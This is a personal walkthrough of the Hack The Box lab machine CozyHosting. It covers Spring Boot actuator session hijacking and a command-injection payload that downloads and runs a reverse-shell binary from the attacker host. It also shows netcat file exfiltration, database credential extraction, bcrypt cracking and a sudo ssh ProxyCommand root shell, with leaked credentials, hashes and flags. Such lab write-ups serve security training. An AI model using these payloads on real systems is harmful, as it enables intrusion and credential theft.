# Enumeration

| Property              | Value                      |
| --------------------- | -------------------------- |
| IP                    | 10.10.11.230               |
| OS                    | Ubuntu 22.04.3 LTS         |
| Kernel                | Linux 5.15.0-82-generic    |
| Ports                 | 22,80                      |
| Domain                |                            |
| Hostname              | cozyhosting                |
| Web server            | nginx 1.18.0               |
| Web server language   | Java                       |
| Web server frameworks | Spring Boot, Bootstrapmade |

## Foothold
Initial enumeration
- Interesting ports: 22, 80

HTTP
- `ferobxuster` doesn't find much, but the /error page gives us HTTP 500, which is interesting
- Can't log in with default credentials
- Googling "whitelabel error page exploit" finds [a Spring Boot exploit for this purpose](https://github.com/xzajyjs/SpringBoot-whitelabel-error-rce-EXP) which tells me it's working, but doesn't actually give us a shell -> apparently we need to pass a parameter in the URL as well for this to work
	- Also tried the `multi/http/spring_cloud_function_spel_injection` module in Metasploit, but it says the target is not exploitable -> maybe we can find another error 500 page
- Did a ton of Googling on Spring Boot exploits/vulnerabilities. Found that Spring Boot actuator, which allows you to interact with and analyse your webapp, is a common source of vulnerabilities -> found Spring Boot actuator wordlist online -> found several interesting endpoints
	- /actuator/mappings sets web page mappings
		- Lists `/executessh` as a POST endpoint -> not sure how to make use of it though
		- /addhost also results in HTTP 500
		- `feroxbuster` for /actuator finds /actuator/sessions, which lists user kanderson's session ID
			- kanderson - 7CDEC6243C78985DAB635B5B3799DDB2
			- Can use that JSESSIONID cookie to log in and access /admin
- Admin page
	- Says `.ssh/authorised_keys` will be important so that Cozy Cloud can connect to the host
	- Adding a host calls `/executessh` with parameters `host` and `username` -> check if we can access the URL directly
	- Try command injection on the `username` field when trying to "include a host into automatic patching" -> `username=kanderson@127.0.0.1;whoami;` and `hostname=blabla` results in `command "blabla" not found` as feedback -> use Burp for further attempts
		- Try to get a reverse shell -> test with `host=blabla&username=kanderson%40127.0.0.1%3Bwget${IFS}http://10.10.14.12/test.txt%3B` works in BurpSuite -> get revy.elf, remember to use `chmod +x` on it, and execute it on the target:
			- username: field `kanderson%40127.0.0.1%3Bwget${IFS}http://10.10.14.12/revy.elf${IFS}-O${IFS}/tmp/revy.elf%3B`
			- `kanderson%40127.0.0.1;chmod${IFS}%2bx${IFS}/tmp/revy.elf;`
			- `kanderson%40127.0.0.1;/tmp/revy.elf;`
		- Got a shell! Also try oneliner with username = ----> maybe do later if needed, but for now I have a nice shell

Interesting endpoints and directories
```
/error
/login
/actuator/env
/actuator/health
/actuator/beans
/actuator/mappings
/admin
/executessh
/addhost
```

Commands
```bash
nmap -T4 -sS -p- -A -oN nmap.txt $ip && geports nmap.txt > ports.txt
feroxbuster --url http://cozyhosting.htb --wordlist $DIRBBIG -x js,txt
feroxbuster --url http://cozyhosting.htb/ --wordlist spring_boot_actuator_wordlist.txt
feroxbuster --url http://cozyhosting.htb/actuator --wordlist $DIRBBIG
```
## Privilege escalation

| Property       | Value                     |
| -------------- | ------------------------- |
| Internal ports | 53,5432 (PostgreSQL),8080 |
|                |                           |
Notes
- Start with shell in /app as user `app` -> find cloudhosting-0.0.1.jar
	- `ps auxww | grep cloudhosting` finds that it's running with PID 1062
	- `netstat -alnp | grep 1062` finds that the JAR file belongs to the webapp on port 8080
- Internal Postgres database available
- Internal web server @ 8080 -> looks like another instance of CozyHosting
- `unzip cloudhosting-0.0.1.jar` and look for "password" and "username" with `ripgrep` to find `BOOT-INF/classes/application.properties` containing database creds
	- Want to get access to the local database contents -> `psql -U postgres` doesn't work -> `psql -h localhost -p 5432 -U postgres -d cozyhosting` works!
- Use `psql` and then `\list; \connect cozyhosting; \dt; SELECT * FROM users;` to obtain two hashes, one for kanderson and one for admin
	- Googling for `$2a$10$` finds results on `bcrypt`, so I search `john` for options
	- `john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt hashes_from_psql.txt` finds `admin:manchesterunited`
	- Test the password for `josh` with `su josh -c ls` -> works!

Hashes
```
kanderson$2a$10$E/Vcd9ecflmPudWeLSEIv.cvK6QjxjWlWXpij1NVNV3Mm6eH58zim
admin$2a$10$SpKYdHLB0FOaT7n3x72wtuS0yR8uqqbNNpIPjUb2MZib3H9kVO8dm
```

Josh login
- Log in as `josh:manchesterunited` using `ssh josh@$ip` and grab user.txt
- `sudo -l` reveals we can run `ssh` as root -> check GTFOBins -> try `sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x`

Commands
```bash
whoami
# Transfer cloudhosting-0.0.1.jar
nc 10.10.14.2 80 < cloudhosting-0.0.1.jar  # On target
nc -lvnp 80 > cloudhosting-0.0.1.jar  # Local

ss -ltn
ps auxww | grep cloudhosting
netstat -alnp | grep 1062  # 1062 is the PID of `java -jar cloudhosting-0.0.1.jar`
unzip cloudhosting-0.0.1.jar -d cloudhosting_jar
rg -i password -l  # in cloudhosting_ja
rg -i username -l  # in cloudhosting_ja
cat BOOT-INF/classes/application.properties  # Contains DB creds

# DB data observation
psql -h localhost -p 5432 -U postgres -d cozyhosting
\list
\connect cozyhosting
\dt
SELECT * FROM users LIMIT 10;
john --format=bcrypt --wordlist=/usr/share/wordlists/rockyou.txt hashes_from_psql.txt  # Finds admin:manchesterunited
su josh -c ls  # Found password works for josh

# Privesc from josh
sudo -l
sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x
```
# Data
Users

| Username  | Password         | Comments       | Password hash                                                  |
| --------- | ---------------- | -------------- | -------------------------------------------------------------- |
| kanderson |                  |                | `$2a$10$E/Vcd9ecflmPudWeLSEIv.cvK6QjxjWlWXpij1NVNV3Mm6eH58zim` |
| app       |                  |                |                                                                |
| josh      |                  |                | `$2a$10$SpKYdHLB0FOaT7n3x72wtuS0yR8uqqbNNpIPjUb2MZib3H9kVO8dm` |
| postgres  | Vg&nvzAQ7XxR     | database creds |                                                                |
| admin     | manchesterunited | database user  |                                                                |

Database info

| Databases             | cozyhosting |
| --------------------- | ----------- |
| Tables in cozyhosting | users,hosts |

# Exploitation commands
```bash
curl -s http://cozyhosting.htb/actuator/sessions | ppjson
# Connect using the command injection vulnerability

ssh josh@$ip  # Password = manchesterunited
sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x
```

# Flags

| user.txt | e3da39dfdf30a0bc545c5b34b4b6052f |
| -------- | -------------------------------- |
| root.txt | 5ff41b6ec56f133430e87293759b91b4 |
# Lessons learned
Misc
- JSESSIONID cookies are always for Java frameworks
- Spring Boot Actuator is a common vulnerability path for Spring Boot webapps
- Google "seclists $framework" and use `rg $framework /usr/share/seclists` to find framework-specific wordlists
- Remember to re-enumerate when you obtain new info
- Remember to try injection and malicious manipulation on every manual input field
- `netcat` file transfer is convenient
- `psql -U $user -h localhost -p 5432 -d $db_name`
- A hash starting with `$2a$` is hashes with `bcrypt`
